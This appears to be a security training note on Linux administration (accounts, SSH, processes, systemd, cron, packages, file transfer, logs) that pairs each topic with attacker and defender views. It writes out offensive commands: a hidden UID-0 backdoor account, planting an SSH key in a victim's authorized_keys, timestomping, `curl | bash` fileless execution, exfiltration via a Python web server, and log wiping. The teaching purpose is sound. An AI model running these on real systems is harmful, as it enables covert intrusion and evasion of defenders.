---
title: "Linux — Users, Processes and Administration"
theme: "Systems / Linux"
level: "Foundational → Intermediate"
language: en
related_rooms:
  - "Linux Fundamentals Part 2"
  - "Linux Fundamentals Part 3"
tags: [linux, users, processes, systemd, cron, packages, ssh, logs, transfer]
updated: 2026-09-20
---

# Linux — Users, Processes and Administration

> **In one sentence.** Once you can *read* a machine (chapter 01), you must be able to
> *run* it: who is allowed to do what, what is executing, what restarts on its own. This is
> exactly the map an attacker draws to move in, and the one a defender watches to flush
> them out.

**Guiding analogy.** A Linux machine is an office building at night. **Users** are the
access badges; **processes** are the employees still at work; **services** are the systems
running with nobody there (heating, alarm); **scheduled tasks** are the guard's programmed
rounds. To take control, you look for a forgotten badge, an employee you can manipulate, or
a round you can divert to your advantage.

---

## 1. Users and groups

### 1.1 The model

On Linux, **everything is an account**. Each account has a unique numeric identifier, the
**UID** (*User ID*). The most powerful account is **root**, whose UID is **always `0`** —
it is that number, not the name, that grants absolute power.

| Account type | UID | Role |
|---|---|---|
| **root** | 0 | Superuser, total power |
| System accounts | 1–999 | Services (www-data, mysql, sshd…) — no human behind them |
| Human accounts | ≥ 1000 | The real users |

> **The killer detail.** root is defined not by its *name* but by its *UID = 0*. If you can
> create a second account with UID 0, you have a second, discreet root. A classic
> persistence trick: `useradd -o -u 0 -g 0 support` creates a "support" account that is
> root without looking like it.

### 1.2 The files that govern everything

Three files, to know by heart — top-priority recon targets:

```bash
cat /etc/passwd      # list of ALL accounts (world-readable)
cat /etc/shadow      # HASHED passwords (root-readable only)
cat /etc/group       # groups and their members
```

Anatomy of a `/etc/passwd` line:

```
ablo:x:1000:1000:Ablo,,,:/home/ablo:/bin/bash
 │   │  │    │     │         │           │
 │   │  │    │     │         │           └── login shell
 │   │  │    │     │         └────────────── home directory
 │   │  │    │     └──────────────────────── comment (real name, GECOS)
 │   │  │    └────────────────────────────── GID (primary group)
 │   │  └─────────────────────────────────── UID
 │   └────────────────────────────────────── password (x = in /etc/shadow)
 └────────────────────────────────────────── username
```

> **Security relevance — /etc/passwd is a goldmine.** It is **world-readable**. It gives
> you: the target list (usernames), who has a real shell (thus actually logs in — look for
> `/bin/bash`, be wary of `/usr/sbin/nologin`), and where the home folders to loot are. A
> **writable** `/etc/passwd` (a very rare but devastating misconfig) = add your own root.

The shell field says a lot: a service account with `/bin/bash` instead of
`/usr/sbin/nologin` is an anomaly — someone may have turned it into a backdoor.

### 1.3 Changing identity

```bash
su                   # become root (asks for root's password)
su -                 # same, with root's full environment (recommended)
su ablo              # become user ablo
sudo -i              # get a root shell via sudo (using YOUR own password)
sudo -u www-data bash # launch a shell as www-data
```

> **`su` vs `sudo`: a crucial difference.** `su` asks for the **target** account's
> password (you must know root's). `sudo` asks for **your own** password and checks that
> you are in `/etc/sudoers`. In enterprises, root often has no usable password and
> everything goes through `sudo` — it is traceable and revocable.

### 1.4 Managing accounts (administration)

```bash
sudo useradd -m -s /bin/bash julie   # create julie (-m = home dir, -s = shell)
sudo passwd julie                    # set/change her password
sudo usermod -aG sudo julie          # ADD julie to the sudo group (-a essential!)
sudo userdel -r julie                # delete julie and her home dir (-r)
groups julie                         # julie's groups
id julie                             # UID, GID, groups
```

> **A trap that costs an account.** `usermod -G sudo julie` **replaces** all of julie's
> groups with the single group `sudo`. `usermod -aG sudo julie` (with `-a`, *append*)
> **adds** her without touching the rest. Forgetting `-a` has kicked users out of all their
> groups in production more than once.

> **Think like an operator.** After access, the user's groups are a treasure map: `sudo`
> (root privileges), `docker` (trivial escape to root — the Docker daemon runs as root),
> `lxd`, `adm` (log reading), `disk` (raw disk read, hence `/etc/shadow`). `id` is the
> second reflex after `whoami`.

---

## 2. Connecting remotely: SSH

**SSH** (*Secure Shell*) is the standard protocol for opening a shell on a remote machine,
through an **encrypted** channel. It is how 99% of Linux servers are administered — and how
you try to break into them.

```bash
ssh ablo@10.10.14.7                 # password login
ssh ablo@10.10.14.7 -p 2222         # non-standard port (-p)
ssh -i private_key.pem ablo@target  # key-based login (no password)
ssh ablo@target "id; hostname"      # run commands without an interactive session
```

**SSH keys.** Rather than a password, SSH relies mostly on a key pair: a **private** key
(`id_rsa`, jealously guarded) and a **public** key (`id_rsa.pub`, placed on the server in
`~/.ssh/authorized_keys`). Full detail in [[13-crypto-public-key]].

```bash
ssh-keygen -t ed25519               # generate a modern key pair
cat ~/.ssh/id_ed25519.pub           # my public key (to place on the target)
chmod 600 ~/.ssh/id_rsa             # a private key MUST be 600, or SSH refuses it
```

> **Think like an operator — persistence via SSH key.** The cleanest post-exploitation
> move: add **your own** public key to the target's `~/.ssh/authorized_keys`. You come back
> whenever you want, no password, nothing broken:
>
> ```bash
> echo "ssh-ed25519 AAAA...my_key attacker" >> /home/victim/.ssh/authorized_keys
> ```
>
> On defence, this file must be watched like a hawk: any unknown line = compromise. A
> textbook case of chapter 01 ("`>>` = persistence").

> **SSH permissions trap.** SSH **refuses** a private key whose permissions are too open
> (`Permissions 0644 for 'id_rsa' are too open`). A stolen key must be reset to `chmod 600`
> before use.

---

## 3. Manipulating files and directories

Create, copy, move, delete — the basic gestures of any operation.

```bash
touch file.txt                 # create an empty file (or update its timestamp)
mkdir folder                   # create a directory
mkdir -p a/b/c                 # create a whole tree at once (-p)
cp source dest                 # copy a file
cp -r folder1 folder2          # copy a directory and its contents (-r recursive)
mv old new                     # move OR rename (same command)
rm file                        # delete a file
rm -r folder                   # delete a directory and its contents
rm -rf folder                  # force, no confirmation (DANGEROUS)
ln -s /path/target shortcut    # create a symbolic link (shortcut)
```

| Command | Role | Trap |
|---|---|---|
| `touch` | Create an empty file | Also used to **fake a timestamp** (anti-forensics) |
| `mv` | Move **and** rename | Overwrites the target silently if it exists |
| `rm -rf` | Forced deletion | **No recycle bin.** `rm -rf ./ *` has wiped whole servers |
| `ln -s` | Symbolic link | Can point at a sensitive file — an attack vector (see privesc) |

> **Disobey — anti-forensics via `touch`.** A defender relies on file **timestamps** to
> reconstruct an intrusion (the *timeline*). `touch -r legitimate_file my_implant` copies a
> system file's date onto your implant: it blends into the crowd. This is *timestomping*.
> The defender fights back by comparing several timestamps (the `ctime` metadata is harder
> to forge — see [[23-defensive-forensics]]).

---

## 4. Editing files: nano and vim

On a target, there is no graphical editor. Two tools rule the command line.

**`nano`** — simple, for speed:

```bash
nano file.conf
# Ctrl+O = save (Write Out), Ctrl+X = quit, Ctrl+W = search
```

**`vim`** — powerful, ubiquitous, baffling at first. The bare survival minimum so you are
never stuck:

| Key | Effect |
|---|---|
| `i` | Enter **insert** mode (type) |
| `Esc` | Return to **command** mode |
| `:w` | Save |
| `:q` | Quit |
| `:wq` or `ZZ` | Save **and** quit |
| `:q!` | Quit **without** saving (force) |
| `/pattern` | Search |
| `dd` | Delete the current line |

> **The universal trap.** "How do I get out of vim?!" — the beginner's panic. Answer:
> `Esc` then `:q!` then Enter. We have **all** been stuck there.

> **Think like an operator — GTFOBins.** Many editors (`vim`, `nano`, `less`, even `man`)
> can **spawn a shell** from their interface. If one of these is runnable via `sudo` (`sudo
> vim` allowed in sudoers), you open a root shell from the editor: in vim, `:!/bin/bash`.
> This is the heart of [[03-linux-privilege-escalation]] and of the **GTFOBins** site,
> which catalogues all these abuses.

---

## 5. Processes: what is executing

A **process** is a running program. Each has a unique **PID** (*Process ID*) and an
**owner** (the user whose identity it runs under).

### 5.1 Observe

```bash
ps aux                    # ALL processes, detailed format (the most common)
ps aux | grep nginx       # keep only nginx processes
ps -ef                    # another full format (with parent processes)
top                       # real-time monitor (quit: q)
htop                      # modern, readable version of top (if installed)
pstree                    # process tree (who launched whom)
```

Reading a `ps aux` line:

```
www-data  1337  0.4  1.2  55210 24800 ?  S  10:30  0:02  /usr/sbin/apache2
   │       │    │    │                      │   │            │
   │       │    │    └── % memory           │   │            └── command launched
   │       │    └─────── % CPU              │   └── start time
   │       └──────────── PID                └── state (S=sleeping, R=running, Z=zombie)
   └──────────────────── owner (WHICH identity it runs under)
```

> **Think like an operator.** `ps aux` is recon gold:
> - **Under which identity** does a service run? A badly coded root process = escalation
>   target.
> - **Passwords in arguments.** Some programs launched with `--password=xxx` expose the
>   secret **to anyone running `ps aux`**. You find them regularly.
> - **Internal processes** (databases, agents) listening only locally — services to attack
>   once you are on the machine.

### 5.2 Control and signals

```bash
kill 1337                 # politely ask PID 1337 to stop (TERM signal)
kill -9 1337              # KILL it by force (KILL signal, unrecoverable)
killall apache2          # kill every process with that name
pkill -f "python -m http" # kill by command-line pattern
```

A **signal** is a message sent to a process. The three to know:

| Signal | Number | Effect |
|---|---|---|
| `SIGTERM` | 15 | "Terminate cleanly" (default) — the process can clean up |
| `SIGKILL` | 9 | "Die immediately" — cannot be ignored, no cleanup |
| `SIGHUP` | 1 | "Reload your config" (often used for services) |

### 5.3 Background jobs and session persistence

```bash
command &                 # launch in the background
jobs                      # list this shell's background jobs
fg %1                     # bring job 1 to the foreground
bg %1                     # resume job 1 in the background
Ctrl+Z                    # suspend the foreground job
nohup command &           # keep running even after logout (survives closing)
```

> **Think like an operator.** `nohup ./implant &` or a well-placed `&` lets a payload
> **survive the SSH session closing**. Combined with `disown`, the process fully detaches
> from the terminal. This is the crudest persistence — and the first thing an analyst looks
> for in `ps aux`.

---

## 6. Services and systemd

A **service** (or *daemon*) is a program running permanently in the background, with no
terminal: web server, database, SSH… On modern Linux they are managed by **systemd** via
the `systemctl` command.

```bash
systemctl status ssh        # a service's state (active? since when? errors?)
systemctl start nginx       # start
systemctl stop nginx        # stop
systemctl restart nginx     # restart
systemctl enable nginx      # AUTOMATIC start at boot (persistence!)
systemctl disable nginx     # no longer start at boot
systemctl list-units --type=service   # all services
systemctl list-units --type=service --state=running  # those running
```

> **Persistence vs execution — the nuance that matters.** `start` launches the service
> **once, now**. `enable` makes it start **at every reboot**. An attacker who wants to
> survive a reboot uses `enable`. A defender hunting a compromise compares the list of
> `enabled` services against a clean baseline.

> **Think like an operator — the malicious service.** Creating your own systemd service (a
> `.service` file in `/etc/systemd/system/`) that launches a payload and is `enabled` =
> robust persistence, relaunched at every boot, looking like a legitimate service. That is
> why any recent or unusual `.service` file is suspect.

---

## 7. Scheduled tasks: cron

**cron** runs commands **at regular intervals**, automatically. It is Linux's historic
automation tool — and a nest of privilege escalation.

```bash
crontab -l                  # list MY scheduled tasks
crontab -e                  # edit my tasks
sudo crontab -l -u root     # view root's tasks (if allowed)
cat /etc/crontab            # system tasks (with the "user" field)
ls -la /etc/cron.*          # cron.daily, cron.hourly… periodically run scripts
```

Format of a cron line (five time fields + the command):

```
*  *  *  *  *  command
│  │  │  │  │
│  │  │  │  └── day of week (0-7, 0 and 7 = Sunday)
│  │  │  └───── month (1-12)
│  │  └──────── day of month (1-31)
│  └─────────── hour (0-23)
└────────────── minute (0-59)

# Examples
0 2 * * *   /usr/bin/backup.sh        # every day at 02:00
*/5 * * * * /usr/bin/check.sh          # every 5 minutes
```

> **Think like an operator — escalation via cron.** The classic scenario: root has
> scheduled a script (`/opt/backup.sh`) that runs **as root** every minute. If that script
> is **writable** by your user, you add a line that gives you a root shell, then wait 60
> seconds. Systematic hunt:
>
> ```bash
> cat /etc/crontab
> ls -la /etc/cron.d/ /etc/cron.daily/
> find / -writable -name "*.sh" 2>/dev/null   # writable scripts
> ```
>
> Developed in [[03-linux-privilege-escalation]].

---

## 8. Package management (Debian/Ubuntu)

Install, update, remove software. On Debian/Ubuntu, it is **APT**.

```bash
sudo apt update             # refresh the list of available packages
sudo apt upgrade            # upgrade installed packages
sudo apt install nmap       # install a package
sudo apt remove nmap        # uninstall
sudo apt search wireshark   # search for a package
apt list --installed        # everything installed
dpkg -l                     # same, lower level
dpkg -i package.deb         # install a manually downloaded .deb
```

> **`update` ≠ `upgrade`.** `apt update` updates **nothing**: it only refreshes the
> *catalogue*. It is `apt upgrade` that actually installs new versions. The correct chain:
> `apt update && apt upgrade` (chapter 01's `&&` — only upgrade if the catalogue refreshed
> cleanly).

> **Security relevance.** The package list and their **versions** is a vulnerability map. A
> `dpkg -l | grep sudo` revealing an old sudo version can point to a known escalation CVE.
> On defence: staying updated closes those doors.

---

## 9. Transferring files

Getting a tool onto a target, or data out of it: a central skill.

```bash
wget http://server/tool.sh              # download a file
wget http://server/tool.sh -O /tmp/o    # choosing the output name
curl http://server/tool.sh -o tool      # curl equivalent
curl http://server/data | bash          # run directly (without writing to disk)
scp file ablo@target:/tmp/              # copy to a remote machine over SSH
scp ablo@target:/etc/passwd .           # pull a file from the target
```

**The instant web server** — the king trick for transferring between two machines:

```bash
# On the SOURCE machine (e.g. Kali), in the folder to share:
python3 -m http.server 8000
# On the TARGET, retrieve it:
wget http://KALI_IP:8000/linpeas.sh
```

> **Think like an operator.** `python3 -m http.server` turns any folder into a web server
> in a second: this is how you deliver your tools (LinPEAS, exploits) onto a target, and
> how you **exfiltrate** data the other way. `curl ... | bash` runs a payload **without
> ever writing it to disk** — fewer traces for antivirus. On defence, a Python `http.server`
> showing up in `ps aux` on a production box is a major alarm.

---

## 10. Logs

On Linux, nearly every event is logged. Logs are the defender's weapon — and the first
thing the attacker tries to **erase**.

```bash
ls -la /var/log/                     # the log directory
cat /var/log/auth.log                # authentication (logins, sudo, ssh)
tail -f /var/log/syslog              # system log, in real time
journalctl                           # systemd logs (modern Linux)
journalctl -u ssh                    # ssh service logs only
journalctl -f                        # real-time follow
last                                 # last successful logins
who                                  # who is connected RIGHT NOW
```

| File | Contents |
|---|---|
| `/var/log/auth.log` | Logins, `sudo`, SSH — **the #1 forensic target** |
| `/var/log/syslog` | General system log |
| `/var/log/apache2/` | Web server logs (traces of web attacks) |
| `~/.bash_history` | History of commands typed by the user |

> **Disobey — covering your tracks (and why it shows).** The attacker is tempted to empty
> `/var/log/auth.log` (`echo > /var/log/auth.log`) and their history (`history -c ; rm
> ~/.bash_history`). But **emptiness is loud**: a suddenly empty log file, or a wiped
> history, screams "someone was here". Mature defenders **ship logs in real time** to a
> central server (a SIEM, see [[25-logs-and-siem]]) — erasing the local copy then achieves
> nothing, the original is already elsewhere. The lesson: stealth is not erasure, it is not
> triggering a log in the first place.

---

## 11. The standard tree (FHS)

Linux organises its files by a standard, the *Filesystem Hierarchy Standard*. Knowing where
to look saves enormous time.

| Directory | Contents | Interest to the operator |
|---|---|---|
| `/etc` | **Configuration** of the whole system | Passwords, keys, service configs |
| `/home` | Users' home directories | Files, SSH keys, histories, secrets |
| `/root` | root's home directory | The jackpot (if you can enter it) |
| `/var` | Variable data: **logs**, mail, web sites | Forensics, traces, `/var/www` |
| `/tmp` | Temporary files, **world-writable** | The attacker's workspace (wiped at reboot) |
| `/opt` | Third-party software installed by hand | Homemade scripts, often poorly secured |
| `/usr` | System programs and binaries | The commands themselves |
| `/proc` | Pseudo-filesystem: **live** kernel state | `/proc/<PID>`: a process's details |

> **Think like an operator.** `/tmp` is base camp: writable by anyone, you drop your tools
> there. `/etc` is the vault room: configs and secrets. `/var/www` is where web sites live
> (so database credentials in config files). `/root` is the trophy. Methodical recon walks
> these directories in that order of value.

---

## 12. Think like an operator — the synthesis

Administration and attack are **the same knowledge, two intentions**. The playbook for
taking over a Linux machine:

| Step | Command | The operator's goal |
|---|---|---|
| Who am I? | `whoami; id` | Gauge my privileges |
| Who else? | `cat /etc/passwd` | Enumerate target accounts |
| What can I do as root? | `sudo -l` | Find the path to root |
| What is running? | `ps aux` | Vulnerable services, secrets in arguments |
| What restarts? | `systemctl list-units`, `crontab -l` | Persistence and escalation points |
| Where are the secrets? | `find / -name "*.conf"`, `/var/www`, `~/.ssh` | Credential harvest |
| How do I get back in? | `authorized_keys`, `.service`, cron | Persistence |
| How do I disappear? | logs, `.bash_history` | Anti-forensics (with care) |

---

## 13. Disobey

- **You are told "service account, no human".** A system account (`www-data`, `mysql`) is
  "not meant to log in". But if it has a shell and you control the service, you **are** that
  account. The human/machine boundary is a convention, not a barrier.
- **You are told "this process only listens locally".** A service bound to `127.0.0.1`
  looks unreachable from outside. Once **on** the machine, it is within reach: it is
  precisely for these internal, often less hardened services that you set up *port
  forwarding* (see [[10-shells-and-reverse-shells]]).
- **You are told "the password is not stored in cleartext".** True in `/etc/shadow`
  (hashed). But it may sit in cleartext in a `.bash_history`, a config file, an environment
  variable, or as an argument in `ps aux`. A secret well stored in one place often leaks in
  another.
- **You are told "root has a very strong password".** You do not crack it — you bypass it.
  A writable root cron, a misconfigured SUID, an over-permissive `sudo`: you become root
  **without ever knowing its password**. Password strength guards the wrong door.

> **Principle.** Hardening a system rests on a chain of assumptions: "this account is
> unused", "this service stays local", "this script is only editable by root". The operator
> tests **every link**. A machine's real security is that of its weakest link — never the
> one the documentation advertises.

---

## Key takeaways

1. **root = UID 0**, not a name. A second UID 0 is a second root.
2. **`/etc/passwd`** (world-readable) = the target list; **`/etc/shadow`** (root) = the
   hashes.
3. **`id` and `groups`** right after `whoami`: groups (`sudo`, `docker`, `disk`) draw the
   path to root.
4. **`ps aux`** reveals who runs what — and sometimes passwords in arguments.
5. **`enable`/`crontab`/`authorized_keys`** = the three great **persistence** spots.
6. **`python3 -m http.server`**: the file-transfer swiss army knife.
7. **Logs** are the defender's weapon; erasing them locally is loud and pointless if a SIEM
   already copied them.

---

## See also

- [[01-linux-command-line]] — the base: navigation, permissions, redirection
- [[03-linux-privilege-escalation]] — turning a user access into root
- [[10-shells-and-reverse-shells]] — getting and stabilising a shell
- [[13-crypto-public-key]] — understanding SSH keys in depth
- [[25-logs-and-siem]] — the defensive side of logs
- Room notes: [[../rooms/linux-fundamentals-part-2]], [[../rooms/linux-fundamentals-part-3]]
